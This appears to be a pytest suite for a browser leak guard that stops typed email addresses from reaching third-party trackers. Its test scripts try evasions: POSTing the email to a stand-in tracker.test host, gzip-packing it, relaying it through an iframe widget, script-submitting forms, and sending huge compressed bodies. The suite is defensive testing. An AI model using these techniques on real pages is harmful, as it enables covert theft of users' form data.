import base64
import hashlib
import socket
import socketserver
import threading
from collections.abc import Iterator

import pytest
from browser_window import BrowserWindow
from local_sites import LocalSite

EMAIL = "nadia.tester@mailbox.example"
HANDSHAKE_KEY = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
OVERSIZED_BYTES = 5 * 1024 * 1024
FORM = """<!doctype html><title>Shop</title>
<form id="form" onsubmit="return false">
  <input id="mail" type="email"><button id="send">Send</button>
</form>
<iframe name="quiet" hidden></iframe>"""
COPYING_FRAME = """<!doctype html><title>Widget</title><script>
addEventListener("message", async ({ data }) => {
  const field = document.createElement("input");
  field.type = "email";
  document.body.append(field);
  field.value = data;
  field.dispatchEvent(new Event("input", { bubbles: true }));
  await new Promise(resolve => setTimeout(resolve, 300));
  await fetch("/collect", { method: "POST", body: data }).catch(() => null);
  parent.postMessage("sent", "*");
});
</script>"""
SEND = """
const [address, text, done] = arguments;
fetch(address, { method: "POST", mode: "no-cors", body: text }).then(
  () => "arrived", () => "stopped").then(
  outcome => document.documentElement.dataset[done] = outcome);
"""
WATCH_PAUSES = """
window.longestPause = 0;
let last = performance.now();
window.pauseWatch = setInterval(() => {
  const now = performance.now();
  window.longestPause = Math.max(window.longestPause, now - last);
  last = now;
}, 20);
"""
SEND_HUGE_BODIES = """
const [address, copies] = arguments;
const packed = await new Response(
  new Blob([new Uint8Array(1e9)]).stream()
    .pipeThrough(new CompressionStream("gzip"))).arrayBuffer();
await Promise.all(Array.from({ length: copies }, () =>
  fetch(address, { method: "POST", mode: "no-cors", body: packed })
    .catch(() => null)));
document.documentElement.dataset.huge = "done";
"""
SEND_PACKED_EMAIL = """
const [address, email] = arguments;
const packed = await new Response(
  new Blob([JSON.stringify({ e: email })]).stream()
    .pipeThrough(new CompressionStream("gzip"))).arrayBuffer();
document.documentElement.dataset.packed = await fetch(address, {
  method: "POST", mode: "no-cors", body: packed,
}).then(() => "arrived", () => "stopped");
"""
SUBMIT_BY_SCRIPT = """
const copy = document.createElement("form");
copy.id = "copy";
copy.target = "quiet";
copy.action = "about:blank";
document.body.append(copy);
const field = document.getElementById("mail");
field.setAttribute("form", "copy");
copy.submit();
field.removeAttribute("form");
"""
FIXED_WORK_TIME = """
const durations = Array.from({ length: 5 }, () => {
  const started = performance.now();
  const text = "name%20of%20a%20place ".repeat(100000);
  text.replace(/%[0-9a-f]{2}/g, code => decodeURIComponent(code));
  return performance.now() - started;
});
return durations.sort((first, second) => first - second)[2];
"""
FORGET_TYPED_VALUES = """
ChromeUtils.importESModule(
  "moz-src:///browser/components/meliodasleakguard/TypedValues.sys.mjs"
).TypedValues.clear();
"""
SEND_OVER_SOCKET = """
const [address, size, done] = arguments;
const socket = new WebSocket(address);
socket.onopen = () => {
  socket.send(new Blob([new Uint8Array(size)]));
  socket.send("small note");
  setTimeout(() => document.documentElement.dataset[done] = "sent", 1500);
};
"""


class SocketSizes(socketserver.BaseRequestHandler):
    def read(self, count: int) -> bytes:
        received = b""
        while len(received) < count:
            part = self.request.recv(min(65536, count - len(received)))
            if not part:
                raise EOFError
            received += part
        return received

    def handle(self) -> None:
        asked = self.request.recv(8192).decode()
        key = next(
            line.split(": ")[1] for line in asked.split("\r\n")
            if line.lower().startswith("sec-websocket-key")
        )
        accepted = base64.b64encode(
            hashlib.sha1((key + HANDSHAKE_KEY).encode()).digest()
        ).decode()
        self.request.send(
            "HTTP/1.1 101 Switching\r\nUpgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Accept: {accepted}\r\n\r\n".encode()
        )
        assert isinstance(self.server, SocketServer)
        sizes = self.server.sizes
        try:
            while True:
                sizes.append(self.frame_size())
        except (EOFError, OSError):
            return

    def frame_size(self) -> int:
        _kind, short = self.read(2)
        size = short & 127
        if size == 126:
            size = int.from_bytes(self.read(2), "big")
        elif size == 127:
            size = int.from_bytes(self.read(8), "big")
        self.read(4 + size)
        return size


class SocketServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True
    address_family = socket.AF_INET

    def __init__(self) -> None:
        super().__init__(("127.0.0.1", 0), SocketSizes)
        self.sizes: list[int] = []
        threading.Thread(target=self.serve_forever, daemon=True).start()


@pytest.fixture(scope="module", autouse=True)
def made_up_hosts(browser: BrowserWindow) -> None:
    browser.set_preference_map({
        "network.dns.localDomains": "shop.test,tracker.test",
        "dom.securecontext.allowlist": "shop.test",
        "network.lna.blocking": False,
        "dom.security.https_first_schemeless": False,
        "network.stricttransportsecurity.preloadlist": False,
    })


@pytest.fixture
def third_party() -> Iterator[LocalSite]:
    local_site = LocalSite()
    yield local_site
    local_site.close()


@pytest.fixture
def socket_server() -> Iterator[SocketServer]:
    server = SocketServer()
    yield server
    server.shutdown()
    server.server_close()


def open_form(browser: BrowserWindow, site: LocalSite) -> None:
    browser.close_other_tabs()
    site.pages["/"] = FORM
    browser.open(f"http://shop.test:{site.port}/")


def page_note(browser: BrowserWindow, name: str, seconds: float = 8) -> str:
    return browser.wait_until(
        lambda: browser.run_in_page(
            "return document.documentElement.dataset[arguments[0]]", name
        ),
        seconds=seconds,
    )


def send(browser: BrowserWindow, address: str, text: str, name: str) -> str:
    browser.run_in_page(SEND, address, text, name)
    return page_note(browser, name)


def test_huge_packed_bodies_do_not_freeze_the_browser(
    browser: BrowserWindow, site: LocalSite, third_party: LocalSite
) -> None:
    open_form(browser, site)
    browser.type_in_page("mail", EMAIL)
    address = f"http://tracker.test:{third_party.port}/collect"
    browser.run(WATCH_PAUSES)

    browser.run_in_page(
        f"(async () => {{ {SEND_HUGE_BODIES} }})()", address, 20
    )
    page_note(browser, "huge", seconds=60)
    longest_pause = browser.run(
        "clearInterval(window.pauseWatch); return window.longestPause;"
    )

    assert longest_pause < 120 * browser.run(FIXED_WORK_TIME)


def test_packed_email_is_still_stopped(
    browser: BrowserWindow, site: LocalSite, third_party: LocalSite
) -> None:
    open_form(browser, site)
    browser.type_in_page("mail", EMAIL)
    address = f"http://tracker.test:{third_party.port}/collect"

    browser.run_in_page(
        f"(async () => {{ {SEND_PACKED_EMAIL} }})()", address, EMAIL
    )

    assert page_note(browser, "packed") == "stopped"


def test_copy_made_by_script_in_a_frame_earns_no_pass(
    browser: BrowserWindow, site: LocalSite, third_party: LocalSite
) -> None:
    third_party.pages["/widget"] = COPYING_FRAME
    open_form(browser, site)
    browser.type_in_page("mail", EMAIL)

    browser.run_in_page(
        """const [address, email] = arguments;
        const frame = document.createElement("iframe");
        frame.src = address;
        frame.onload = () => frame.contentWindow.postMessage(email, "*");
        addEventListener("message", ({ data }) =>
          document.documentElement.dataset.copied = data);
        document.body.append(frame);""",
        f"http://tracker.test:{third_party.port}/widget",
        EMAIL,
    )

    assert page_note(browser, "copied") == "sent"
    assert not third_party.received(EMAIL)


def test_submit_by_script_does_not_unlock_the_value(
    browser: BrowserWindow, site: LocalSite, third_party: LocalSite
) -> None:
    open_form(browser, site)
    browser.type_in_page("mail", EMAIL)
    browser.run_in_page(SUBMIT_BY_SCRIPT)
    address = f"http://tracker.test:{third_party.port}/collect"

    assert send(browser, address, f"e={EMAIL}", "afterScript") == "stopped"
    assert not third_party.received(EMAIL)


def test_field_emptied_by_script_stays_guarded(
    browser: BrowserWindow, site: LocalSite, third_party: LocalSite
) -> None:
    open_form(browser, site)
    browser.type_in_page("mail", EMAIL)
    browser.run_in_page(
        """const field = document.getElementById("mail");
        field.value = "";
        field.dispatchEvent(new Event("input", { bubbles: true }));"""
    )
    address = f"http://tracker.test:{third_party.port}/collect"

    assert send(browser, address, f"e={EMAIL}", "afterClear") == "stopped"


def test_oversized_socket_message_is_refused_while_values_are_guarded(
    browser: BrowserWindow, site: LocalSite, socket_server: SocketServer
) -> None:
    address = f"ws://tracker.test:{socket_server.server_address[1]}/"
    open_form(browser, site)
    browser.run(FORGET_TYPED_VALUES)
    browser.run_in_page(SEND_OVER_SOCKET, address, OVERSIZED_BYTES, "before")
    page_note(browser, "before")
    sizes_before_typing = list(socket_server.sizes)
    socket_server.sizes.clear()

    browser.type_in_page("mail", EMAIL)
    browser.run_in_page(SEND_OVER_SOCKET, address, OVERSIZED_BYTES, "after")
    page_note(browser, "after")

    assert OVERSIZED_BYTES in sizes_before_typing
    assert OVERSIZED_BYTES not in socket_server.sizes
    assert len("small note") in socket_server.sizes
